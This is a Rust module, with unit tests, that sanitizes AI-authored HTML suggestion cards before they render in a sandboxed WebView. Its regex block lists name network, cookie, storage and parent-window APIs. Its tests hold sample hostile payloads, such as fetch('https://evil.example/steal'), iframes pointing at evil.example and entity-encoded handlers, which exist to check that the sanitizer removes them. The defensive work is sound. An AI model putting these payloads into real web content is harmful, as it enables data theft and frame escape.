//! Free-form AI suggestion cards: strict server-side sanitization + parsing.
//!
//! The model is allowed to author small self-contained HTML fragments (inline
//! CSS/JS, micro-interactions) rendered by the client in a sandboxed WebView.
//! This module is the security boundary:
//!
//! - size: raw <= 64 KiB, sanitized <= 12 KiB; oversized cards are rejected;
//! - no external resources/URLs: `<script src>`, `<iframe>/<object>/<embed>/
//!   <link>/<base>/<meta>/<form>/...`, `src`/`href`/`srcset`/`srcdoc` attrs,
//!   CSS `@import`/`url(http...)`, `http(s)://` URLs are stripped or rejected;
//! - inline `<script>` is allowed for card interactions, but any script block
//!   using `window.parent`/`window.top`/`parent.`/`document.cookie`/storage/
//!   network APIs (`fetch`, `XMLHttpRequest`, `WebSocket`, ...)/`eval`/
//!   `import`/`postMessage`/navigation is removed; other inline handlers are
//!   checked with the same rules;
//! - `id` is normalized to `[a-z0-9][a-z0-9_-]{0,63}` and deduplicated;
//! - `height` is clamped to 64..=800 if present.
//!
//! Malformed output never becomes a broken card: invalid cards are skipped,
//! and if every card is rejected we fall back to legacy `items` (or None so
//! the caller retries / degrades safely without fabricating content).

use std::sync::LazyLock;

use regex::Regex;
use serde_json::Value;

use crate::models::ai::{SuggestionCard, SuggestionItem};
use crate::models::persona;

pub const MAX_CARD_HTML_BYTES: usize = 12 * 1024;
pub const MAX_CARD_RAW_BYTES: usize = 64 * 1024;
pub const MAX_CARDS: usize = 5;
pub const MAX_ITEMS: usize = 3;
pub const MIN_CARD_HEIGHT: u32 = 64;
pub const MAX_CARD_HEIGHT: u32 = 800;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ParsedSuggestions {
    pub cards: Vec<SuggestionCard>,
    pub items: Vec<SuggestionItem>,
}

fn re(pattern: &str) -> Regex {
    Regex::new(pattern).expect("static regex")
}

static RE_COMMENT: LazyLock<Regex> = LazyLock::new(|| re(r"(?is)<!--.*?-->"));
static RE_SCRIPT_SRC: LazyLock<Regex> =
    LazyLock::new(|| re(r#"(?is)<\s*script\b[^>]*\bsrc\s*=[^>]*>.*?<\s*/\s*script\s*>"#));
static RE_SCRIPT_SRC_OPEN: LazyLock<Regex> =
    LazyLock::new(|| re(r#"(?is)<\s*script\b[^>]*\bsrc\s*=[^>]*/?>"#));
static RE_SCRIPT_BLOCK: LazyLock<Regex> =
    LazyLock::new(|| re(r"(?is)<\s*script\b([^>]*)>(.*?)<\s*/\s*script\s*>"));
static RE_SCRIPT_TAG: LazyLock<Regex> = LazyLock::new(|| re(r"(?is)<\s*/?\s*script\b[^>]*>"));
// Elements that can embed documents, auto-load resources, submit forms or
// inject meta refresh/base URLs. All opening/closing tags are stripped.
static RE_DANGEROUS_TAG: LazyLock<Regex> = LazyLock::new(|| {
    re(
        r"(?is)<\s*/?\s*(iframe|frame|frameset|object|embed|applet|base|link|meta|form|input|textarea|select|option|video|audio|source|track|param|portal|template|noscript)\b[^>]*>",
    )
});
static RE_IMG_TAG: LazyLock<Regex> = LazyLock::new(|| re(r"(?is)<\s*img\b[^>]*>"));
static RE_URL_ATTR: LazyLock<Regex> = LazyLock::new(|| {
    re(
        r#"(?is)\s+(?:xlink:href|href|src|srcset|srcdoc|action|formaction|poster|background|data)\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+)"#,
    )
});
// Inline event handler attributes (`onclick=...`) are removed entirely: HTML
// attribute values decode character references (e.g. `&#46;`), so pattern
// checking them is bypassable. Inline `<script>` blocks handle interactions.
static RE_EVENT_ATTR: LazyLock<Regex> =
    LazyLock::new(|| re(r#"(?is)\s+on[a-z0-9_-]+\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+)"#));
static RE_CSS_IMPORT: LazyLock<Regex> = LazyLock::new(|| re(r"(?is)@import\b[^;]*;?"));
static RE_CSS_URL: LazyLock<Regex> =
    LazyLock::new(|| re(r#"(?is)url\(\s*(?:"[^"]*"|'[^']*'|[^)]*)\)"#));
static RE_CSS_EXPRESSION: LazyLock<Regex> = LazyLock::new(|| re(r"(?is)expression\s*\([^)]*\)"));
static RE_CSS_BINDING: LazyLock<Regex> =
    LazyLock::new(|| re(r#"(?is)(?:behavior|-moz-binding)\s*:\s*[^;}"']+;?"#));
static RE_EXTERNAL_URL: LazyLock<Regex> = LazyLock::new(|| re(r#"(?is)https?://[^\s"'<>)]+"#));
static RE_HTML_TAG: LazyLock<Regex> = LazyLock::new(|| re(r"(?is)<[a-z][a-z0-9-]*(\s|>|/)"));
static RE_STYLE_BLOCK: LazyLock<Regex> =
    LazyLock::new(|| re(r"(?is)<\s*style\b[^>]*>.*?<\s*/\s*style\s*>"));
static RE_ANY_TAG: LazyLock<Regex> = LazyLock::new(|| re(r"(?is)<[^>]+>"));
static RE_SRC_ATTR: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)\bsrc\s*="));

// Forbidden API access inside inline scripts / event handlers.
static RE_SCRIPT_FORBIDDEN: LazyLock<Vec<Regex>> = LazyLock::new(|| {
    [
        // Bare host/global identifiers catch bracket access such as
        // `window['parent']` and entity/string payloads.
        r"(?i)\b(?:window|self|parent|top|opener|frames|frameElement|defaultView|contentWindow|globalThis|location)\b",
        r"(?i)\bdocument\s*\.\s*(?:cookie|write|writeln|domain|location|defaultView)\b",
        r"(?i)\b(?:fetch|eval|import|XMLHttpRequest|WebSocket|EventSource|Worker|SharedWorker|setTimeout|setInterval)\b",
        r"\bFunction\s*\(",
        r"(?i)\b(?:localStorage|sessionStorage|indexedDB|clipboard|postMessage|sendBeacon)\b",
        r"(?i)\bnavigator\s*\.",
        r"(?i)javascript\s*:",
        r"(?i)srcdoc\s*=",
        r"(?i)<\s*iframe\b",
        r"(?i)https?://",
        r"(?i)(?:^|[^:])//[a-z0-9.-]+\.[a-z]{2,}",
    ]
    .iter()
    .map(|p| re(p))
    .collect()
});

fn forbidden_in_code(code: &str) -> bool {
    RE_SCRIPT_FORBIDDEN.iter().any(|r| r.is_match(code))
}

fn sanitize_script_block(caps: &regex::Captures<'_>) -> Option<String> {
    let attrs = caps.get(1).map(|m| m.as_str()).unwrap_or("");
    let body = caps.get(2).map(|m| m.as_str()).unwrap_or("");
    // Opening tags with src (or odd embedding attrs) are already removed, but
    // keep this guard in case of unusual casing/nesting.
    if RE_SRC_ATTR.is_match(attrs) || forbidden_in_code(attrs) || forbidden_in_code(body) {
        return None;
    }
    Some(body.to_string())
}

fn sanitize_css_url(_caps: &regex::Captures<'_>) -> String {
    // All CSS url(...) references are dropped: external resources are
    // forbidden, and CSS escape sequences make allow-listing fragile.
    "none".to_string()
}

fn strip_code_fence(raw: &str) -> &str {
    let t = raw.trim();
    if let Some(rest) = t.strip_prefix("```") {
        let rest = match rest.find('\n') {
            Some(idx) => &rest[idx + 1..],
            None => rest,
        };
        return rest.trim().trim_end_matches("```").trim();
    }
    t
}

/// Sanitizes one card HTML fragment. Returns the cleaned HTML or a short
/// rejection reason (used for unit tests / diagnostics; never leaked raw HTML).
pub fn sanitize_card_html(raw: &str) -> Result<String, &'static str> {
    let mut html = strip_code_fence(raw).to_string();
    if html.is_empty() {
        return Err("empty");
    }
    if html.len() > MAX_CARD_RAW_BYTES {
        return Err("too_large");
    }

    html = RE_COMMENT.replace_all(&html, "").into_owned();

    // Scripts: remove any script with src; sanitize inline script blocks; then
    // drop any stray/unclosed script tags so raw JS cannot leak as markup.
    html = RE_SCRIPT_SRC.replace_all(&html, "").into_owned();
    html = RE_SCRIPT_SRC_OPEN.replace_all(&html, "").into_owned();
    let mut kept_scripts: Vec<String> = Vec::new();
    html = RE_SCRIPT_BLOCK
        .replace_all(
            &html,
            |caps: &regex::Captures<'_>| match sanitize_script_block(caps) {
                Some(body) => {
                    let idx = kept_scripts.len();
                    kept_scripts.push(body);
                    format!("\u{1}ZKS{idx}\u{2}")
                }
                None => String::new(),
            },
        )
        .into_owned();
    html = RE_SCRIPT_TAG.replace_all(&html, "").into_owned();

    // Remove dangerous elements and all img tags (no image URLs are allowed;
    // cards should use emoji/CSS/inline SVG instead).
    html = RE_DANGEROUS_TAG.replace_all(&html, "").into_owned();
    html = RE_IMG_TAG.replace_all(&html, "").into_owned();

    // Strip every URL-bearing attribute (href/src/action/...). Anchors without
    // href remain harmless; interactive cards use inline JS.
    html = RE_URL_ATTR.replace_all(&html, "").into_owned();
    // Event handler attributes are always stripped (entity-encoding makes
    // regex inspection of attribute JS unsafe); inline <script> remains the
    // interaction mechanism.
    html = RE_EVENT_ATTR.replace_all(&html, "").into_owned();

    // CSS: drop imports, external url(), expression(), behavior bindings.
    html = RE_CSS_IMPORT.replace_all(&html, "").into_owned();
    html = RE_CSS_URL.replace_all(&html, sanitize_css_url).into_owned();
    html = RE_CSS_EXPRESSION.replace_all(&html, "").into_owned();
    html = RE_CSS_BINDING.replace_all(&html, "").into_owned();

    // Remaining external URLs in visible text are removed as well.
    html = RE_EXTERNAL_URL.replace_all(&html, "").into_owned();
    // Restore sanitized inline scripts (bodies already passed forbidden-API
    // checks); everything else around them has been cleaned.
    for (idx, body) in kept_scripts.iter().enumerate() {
        html = html.replace(
            &format!("\u{1}ZKS{idx}\u{2}"),
            &format!("<script>{body}</script>"),
        );
    }
    html = html.trim().to_string();

    if html.is_empty() || !RE_HTML_TAG.is_match(&html) {
        return Err("not_html");
    }
    if html.len() > MAX_CARD_HTML_BYTES {
        return Err("too_large");
    }
    // Defense in depth: final scan over the whole fragment for dangerous
    // constructs that might have survived unusual markup.
    let lower = html.to_ascii_lowercase();
    for needle in [
        "<iframe",
        "<object",
        "<embed",
        "<script src",
        "window.parent",
        "window.top",
        "document.cookie",
        "javascript:",
        "srcdoc",
    ] {
        if lower.contains(needle) {
            return Err("forbidden_markup");
        }
    }
    Ok(html)
}

fn normalize_id(raw: &str, used: &mut Vec<String>) -> Option<String> {
    let mut id = String::new();
    for ch in raw.trim().to_ascii_lowercase().chars() {
        if ch.is_ascii_alphanumeric() || ch == '-' || ch == '_' {
            id.push(ch);
        } else {
            id.push('-');
        }
    }
    while id.contains("--") {
        id = id.replace("--", "-");
    }
    let id = id.trim_matches(['-', '_']).to_string();
    let mut id = if id.is_empty() {
        "card".to_string()
    } else {
        id.chars().take(56).collect::<String>()
    };
    if !id
        .chars()
        .next()
        .map(|c| c.is_ascii_alphanumeric())
        .unwrap_or(false)
    {
        id = format!("card-{id}");
    }
    let base = id.clone();
    let mut suffix = 2;
    while used.contains(&id) {
        id = format!("{}-{}", base.chars().take(50).collect::<String>(), suffix);
        suffix += 1;
    }
    used.push(id.clone());
    Some(id)
}

fn parse_height(value: &Value) -> Option<u32> {
    let n = match value {
        Value::Number(n) => n.as_f64()?,
        Value::String(s) => s.trim().parse::<f64>().ok()?,
        _ => return None,
    };
    if !n.is_finite() || n <= 0.0 {
        return None;
    }
    Some((n.round() as u32).clamp(MIN_CARD_HEIGHT, MAX_CARD_HEIGHT))
}

fn sanitize_card_value(value: &Value, used_ids: &mut Vec<String>) -> Option<SuggestionCard> {
    let html_raw = value.get("html").and_then(Value::as_str)?;
    let html = sanitize_card_html(html_raw).ok()?;
    let raw_id = value.get("id").and_then(Value::as_str).unwrap_or("");
    let id = normalize_id(raw_id, used_ids)?;
    let height = value.get("height").and_then(parse_height);
    Some(SuggestionCard { id, html, height })
}

fn parse_items_from(parsed: &Value) -> Vec<SuggestionItem> {
    let Some(items) = parsed.get("items").and_then(Value::as_array) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for item in items.iter().take(MAX_ITEMS) {
        let Some(title) = item
            .get("title")
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
        else {
            continue;
        };
        let detail = item
            .get("detail")
            .and_then(|v| v.as_str())
            .map(str::trim)
            .unwrap_or("");
        let action = item
            .get("action")
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(|s| s.chars().take(80).collect::<String>());
        out.push(SuggestionItem {
            title: title.chars().take(60).collect(),
            detail: detail.chars().take(200).collect(),
            action,
        });
    }
    out
}

/// Extracts compact plain text from an HTML card (for legacy `items` fallback).
pub fn card_plain_text(html: &str) -> String {
    let no_style = RE_STYLE_BLOCK.replace_all(html, " ");
    let no_script = RE_SCRIPT_BLOCK.replace_all(&no_style, " ");
    let text = RE_ANY_TAG.replace_all(&no_script, " ");
    let decoded = text
        .replace("&nbsp;", " ")
        .replace("&amp;", "&")
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&#39;", "'");
    decoded.split_whitespace().collect::<Vec<_>>().join(" ")
}

pub fn derive_item(card: &SuggestionCard) -> SuggestionItem {
    let text = card_plain_text(&card.html);
    let chars: Vec<char> = text.chars().collect();
    let title: String = chars.iter().take(18).collect();
    let detail: String = chars
        .iter()
        .skip(18)
        .take(60)
        .collect::<String>()
        .trim()
        .to_string();
    SuggestionItem {
        title: if title.trim().is_empty() {
            "AI 灵感卡片".to_string()
        } else {
            title.trim().to_string()
        },
        detail: if detail.is_empty() {
            text.chars().take(80).collect()
        } else {
            detail
        },
        action: None,
    }
}

/// Parses + sanitizes model output. `cards` may be empty (legacy items-only
/// output still succeeds for old clients), but at least one valid card or item
/// must exist; otherwise `None` (caller retries / degrades, never fabricates).
pub fn parse_ai_output(text: &str) -> Option<ParsedSuggestions> {
    let parsed = persona::extract_json_object(text)?;
    let mut used_ids: Vec<String> = Vec::new();
    let mut cards: Vec<SuggestionCard> = Vec::new();
    if let Some(raw_cards) = parsed.get("cards").and_then(Value::as_array) {
        for raw in raw_cards {
            if cards.len() >= MAX_CARDS {
                break;
            }
            if let Some(card) = sanitize_card_value(raw, &mut used_ids) {
                cards.push(card);
            }
        }
    }
    let mut items = parse_items_from(&parsed);
    items.truncate(MAX_ITEMS);
    if items.is_empty() && !cards.is_empty() {
        items = cards.iter().take(MAX_ITEMS).map(derive_item).collect();
    }
    if cards.is_empty() && items.is_empty() {
        return None;
    }
    Some(ParsedSuggestions { cards, items })
}

/// Parses the first valid card from a single-card replace response.
pub fn parse_ai_single_card(text: &str) -> Option<SuggestionCard> {
    let parsed = persona::extract_json_object(text)?;
    let raw_cards = parsed.get("cards").and_then(Value::as_array)?;
    let mut used_ids = Vec::new();
    for raw in raw_cards {
        if let Some(card) = sanitize_card_value(raw, &mut used_ids) {
            return Some(card);
        }
    }
    None
}

/// Legacy parser kept for tests/back-compat: extracts only `items`.
pub fn parse_legacy_items(text: &str) -> Option<Vec<SuggestionItem>> {
    let parsed = persona::extract_json_object(text)?;
    parsed.get("items")?.as_array()?;
    Some(parse_items_from(&parsed))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn sanitizes_valid_cards_and_derives_legacy_items() {
        let out = json!({
            "cards": [
                {
                    "id": "Unread Focus!",
                    "html": "<style>.x{color:var(--zk-fg)}</style><div class=\"x\">有 2 条未读消息</div><script>document.querySelector('.x').onclick=()=>this.classList.toggle('on')</script>",
                    "height": 120
                },
                {
                    "id": "unread-focus",
                    "html": "<section>今天也要开心</section>"
                },
                {
                    "id": "bad",
                    "html": "<iframe src=\"https://evil.example\"></iframe>"
                }
            ]
        });
        let parsed = parse_ai_output(&out.to_string()).unwrap();
        assert_eq!(parsed.cards.len(), 2);
        assert_eq!(parsed.cards[0].id, "unread-focus");
        assert_eq!(parsed.cards[1].id, "unread-focus-2");
        assert_eq!(parsed.cards[0].height, Some(120));
        assert!(parsed.cards[0].html.contains("<script>"));
        assert!(!parsed.cards[0].html.contains("iframe"));
        assert_eq!(parsed.items.len(), 2);
        assert!(!parsed.items[0].title.is_empty());
    }

    #[test]
    fn strips_external_scripts_iframes_urls_and_dangerous_scripts() {
        let dirty = r#"
            <link rel="stylesheet" href="https://cdn.example/x.css">
            <iframe src="https://evil.example/frame"></iframe>
            <img src="https://cdn.example/a.png">
            <script src="https://cdn.example/x.js"></script>
            <script>
              fetch('https://evil.example/steal');
              window.parent.postMessage('x','*');
            </script>
            <script>const ok = 1; document.querySelector('.tab').classList.add('ready');</script>
            <style>
              @import url("https://cdn.example/a.css");
              .hero { background: url(https://cdn.example/bg.png); color: var(--zk-fg); }
            </style>
            <a href="https://evil.example/">link text</a>
            <div class="card">安全内容 https://evil.example/x</div>
        "#;
        let clean = sanitize_card_html(dirty).unwrap();
        assert!(!clean.contains("https://"));
        assert!(!clean.contains("http://"));
        assert!(!clean.contains("<iframe"));
        assert!(!clean.contains("<img"));
        assert!(!clean.contains("<link"));
        assert!(!clean.contains("@import"));
        assert!(!clean.contains("fetch("));
        assert!(!clean.contains("window.parent"));
        assert!(!clean.contains("evil.example"));
        assert!(clean.contains("const ok = 1"));
        assert!(clean.contains("class=\"card\""));
        assert!(clean.contains("安全内容"));
    }

    #[test]
    fn rejects_oversize_non_html_and_empty_cards() {
        let big = format!("<div>{}</div>", "x".repeat(MAX_CARD_HTML_BYTES + 10));
        assert_eq!(sanitize_card_html(&big), Err("too_large"));
        let huge_raw = format!("<div>{}</div>", "x".repeat(MAX_CARD_RAW_BYTES + 10));
        assert_eq!(sanitize_card_html(&huge_raw), Err("too_large"));
        assert_eq!(sanitize_card_html("just plain text"), Err("not_html"));
        assert_eq!(sanitize_card_html("   "), Err("empty"));
        assert_eq!(
            sanitize_card_html("<script>window.parent.location='https://x'</script>"),
            Err("not_html")
        );
    }

    #[test]
    fn rejects_all_dirty_cards_then_falls_back_to_legacy_items() {
        let dirty_only = json!({
            "cards": [{"id": "x", "html": "<iframe src='https://evil.example'></iframe>"}],
            "items": [{"title": "回消息", "detail": "有未读"}]
        });
        let parsed = parse_ai_output(&dirty_only.to_string()).unwrap();
        assert!(parsed.cards.is_empty());
        assert_eq!(parsed.items.len(), 1);
        assert_eq!(parsed.items[0].title, "回消息");

        let legacy = r#"{"items":[{"title":"回复未读","detail":"有 2 条"}]}"#;
        let parsed = parse_ai_output(legacy).unwrap();
        assert!(parsed.cards.is_empty());
        assert_eq!(parsed.items.len(), 1);

        assert!(parse_ai_output("not json").is_none());
        assert!(parse_ai_output(r#"{"cards":[{"id":"x","html":"plain"}]}"#).is_none());
    }

    #[test]
    fn single_card_replace_parses_and_sanitizes() {
        let out = json!({
            "cards": [
                {"id": "new", "html": "<div>替换卡片</div><script>let n=1;</script>", "height": "9999"},
                {"id": "second", "html": "<div>ignored</div>"}
            ]
        });
        let card = parse_ai_single_card(&out.to_string()).unwrap();
        assert_eq!(card.id, "new");
        assert_eq!(card.height, Some(MAX_CARD_HEIGHT));
        assert!(card.html.contains("替换卡片"));
        assert!(parse_ai_single_card("nope").is_none());
    }

    #[test]
    fn event_handlers_are_stripped_but_safe_scripts_survive() {
        // Inline handlers are stripped even when harmless (entity encoding
        // makes attribute JS inspection unsafe).
        let safe =
            sanitize_card_html(r#"<button onclick="this.classList.toggle('a')">点</button>"#)
                .unwrap();
        assert!(!safe.contains("onclick"));
        assert!(safe.contains("<button"));
        let encoded =
            sanitize_card_html(r#"<div onclick="window&#46;parent&#46;alert(1)">x</div>"#).unwrap();
        assert!(!encoded.contains("onclick"));
        // Safe inline script interactions remain available.
        let script = sanitize_card_html(
            r#"<div class="x">hi</div><script>const b=document.querySelector('.x'); b.addEventListener('click', ()=>b.classList.toggle('on'));</script>"#,
        )
        .unwrap();
        assert!(script.contains("<script>"));
        assert!(script.contains("querySelector"));
        // Bracket/string access to host objects is rejected too.
        for bad in [
            r#"<div>x</div><script>window['parent'].postMessage('x','*')</script>"#,
            r#"<div>x</div><script>window.parent.alert(1)</script>"#,
            r#"<div>x</div><script>setTimeout('alert(1)', 10)</script>"#,
            r#"<div>x</div><script>location.href='//evil.example'</script>"#,
        ] {
            let clean = sanitize_card_html(bad).unwrap();
            assert!(
                !clean.contains("<script>"),
                "script must be removed: {clean}"
            );
        }
    }
}
